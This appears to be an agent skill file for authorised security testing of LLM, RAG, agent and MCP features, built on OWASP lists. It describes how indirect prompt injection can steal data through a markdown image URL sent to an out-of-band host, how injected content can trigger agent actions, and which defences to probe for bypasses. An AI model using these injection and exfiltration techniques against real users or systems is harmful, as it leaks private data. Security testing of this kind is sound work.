---
name: llm-ai-surface
description: Security testing of LLM, RAG, agent and MCP features using the OWASP Top 10 for LLM Applications (2026 edition), OWASP Top 10 for Agentic Applications (2026) and the OWASP MCP Top 10 (beta) - indirect prompt injection with OOB exfiltration proofs, excessive agency, cross-tenant RAG leakage, output handling. Load for any AI feature in scope.
---
# AI / LLM / agent attack surface

## OWASP Top 10 for LLM Applications - 2026 edition (2025 id in brackets)
LLM01 Prompt Injection [01] · LLM02 Sensitive Information Disclosure [02] · LLM03 Excessive Agency [06] · LLM04 Supply Chain [03] · LLM05 Data and Model Poisoning [04] · LLM06 Unbounded Consumption [10] · LLM07 Misinformation [09] · LLM08 Hidden Context Exposure [07, System Prompt Leakage] · LLM09 Vector and Embedding Weaknesses [08] · LLM10 Improper Output Handling [05].

## OWASP Top 10 for Agentic Applications (2026)
ASI01 Agent Goal Hijack · ASI02 Tool Misuse and Exploitation · ASI03 Identity and Privilege Abuse · ASI04 Agentic Supply Chain Vulnerabilities · ASI05 Unexpected Code Execution · ASI06 Memory and Context Poisoning · ASI07 Insecure Inter-Agent Communication · ASI08 Cascading Failures · ASI09 Human-Agent Trust Exploitation · ASI10 Rogue Agents.

## OWASP MCP Top 10 (beta)
MCP01 Token Mismanagement & Secret Exposure · MCP02 Privilege Escalation via Scope Creep · MCP03 Tool Poisoning · MCP04 Supply Chain & Dependency Tampering · MCP05 Command Injection & Execution · MCP06 Prompt Injection via Contextual Payloads · MCP07 Insufficient AuthN/AuthZ · MCP08 Lack of Audit and Telemetry · MCP09 Shadow MCP Servers · MCP10 Context Injection & Over-Sharing.

## What programs pay for (impact on *another* user or the business)
1. **Indirect prompt injection → exfiltration (LLM01 → LLM02).** Attacker content (a doc, an email, a calendar invite, a web page, a profile, a code comment) is processed for the victim, and the model leaks the victim's data through a rendered **markdown image or link** (`![x](https://<oob>/?d=...)`), a tool call or a URL fetch. Proof: an OOB callback carrying the *victim test account's* marker.
2. **Excessive agency (LLM03, ASI02).** Injected content triggers actions for the victim (sending mail, sharing files, changing settings, purchases) without confirmation. Proof: a read-back on the victim test account.
3. **Cross-tenant RAG (LLM09).** Retrieval that ignores document ACLs. Proof: a triad with a marker in tenant B's document.
4. **Output handling (LLM10).** Model output rendered as HTML (XSS, validate with `xss-browser`), or passed to SQL, a shell, a URL fetch, a template, or a terminal (ANSI injection).
5. **Hidden context exposure (LLM08)** only matters when the hidden context contains secrets or authorisation logic.

## Testing discipline
- Inventory the inputs (user, retrieval, tools, web, email, files, memory) and the outputs (UI rendering, links, images, tools, other agents, code execution).
- Payloads are short, labelled as a security test, and removed afterwards.
- LLM behaviour is probabilistic. Run k attempts and report the success rate. A single success is still a finding when the impact is proven.

## Defences to probe (and report when bypassed)
Image/link allowlists for markdown rendering, confirmation dialogs for tool actions, spotlighting or delimiting of untrusted content, output encoding, per-tenant retrieval filters, MCP tool allowlists and scoped tokens.
